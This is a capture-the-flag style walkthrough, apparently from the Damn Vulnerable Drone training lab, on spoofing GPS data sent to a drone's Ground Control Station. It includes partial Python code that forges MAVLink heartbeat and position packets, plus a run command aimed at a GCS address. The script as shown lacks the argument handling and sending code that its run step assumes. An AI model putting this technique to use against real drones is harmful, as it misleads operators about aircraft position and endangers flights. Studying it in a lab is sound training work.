# GPS Spoofing

**Category:** Protocol Tampering

**Tagline:** *Spoofing the drone's GPS data to mislead the Ground Control Station (GCS) about the drone's actual location.*

**Source:** [Damn Vulnerable Drone Wiki](https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/GPS-Spoofing)

---

## Description

GPS spoofing involves sending false GPS data to the Ground Control Station (GCS) to mislead it about the drone's actual location. This can cause the operator to make incorrect decisions based on the spoofed data.

---

## Resources

- [MAVLink Protocol](https://mavlink.io/en/)
- [PyMAVLink Documentation](https://mavlink.io/en/mavgen_python/)

---

## Solution Guide

### Step 1. Setup

Install required Python libraries:

```bash
sudo apt-get update
sudo apt-get install python3 python3-pip
pip3 install pymavlink scapy
```

### Step 2. Create the Script

Create a file called `gps-spoofing.py` and paste the following:

```python
from pymavlink import mavutil
from scapy.all import *
import time
import sys

def create_heartbeat():
    mav = mavutil.mavlink.MAVLink(None)
    mav.srcSystem = 1
    mav.srcComponent = 1
    return mav.heartbeat_encode(
        type=mavutil.mavlink.MAV_TYPE_QUADROTOR,
        autopilot=mavutil.mavlink.MAV_AUTOPILOT_ARDUPILOTMEGA,
        base_mode=mavutil.mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED,
        custom_mode=3,
        system_status=mavutil.mavlink.MAV_STATE_ACTIVE,
        mavlink_version=3
    ).pack(mav)

def create_gps_packet(mav, lat, lon, alt):
    return mav.global_position_int_encode(
        time_boot_ms=int(time.time() * 1000),
        lat=int(lat * 1e7),
        lon=int(lon * 1e7),
        alt=int(alt * 1000),
        relative_alt=int(alt * 1000),
        vx=0, vy=0, vz=0,
        hdg=0
    ).pack(mav)
```

### Step 3. Run the Script

```bash
python3 gps-spoofing.py --target <GCS-IP> --lat <FAKE-LAT> --lon <FAKE-LON>
```

### Expected Outcome

The GCS map view will show the drone at the spoofed coordinates while the drone physically remains at its real position.
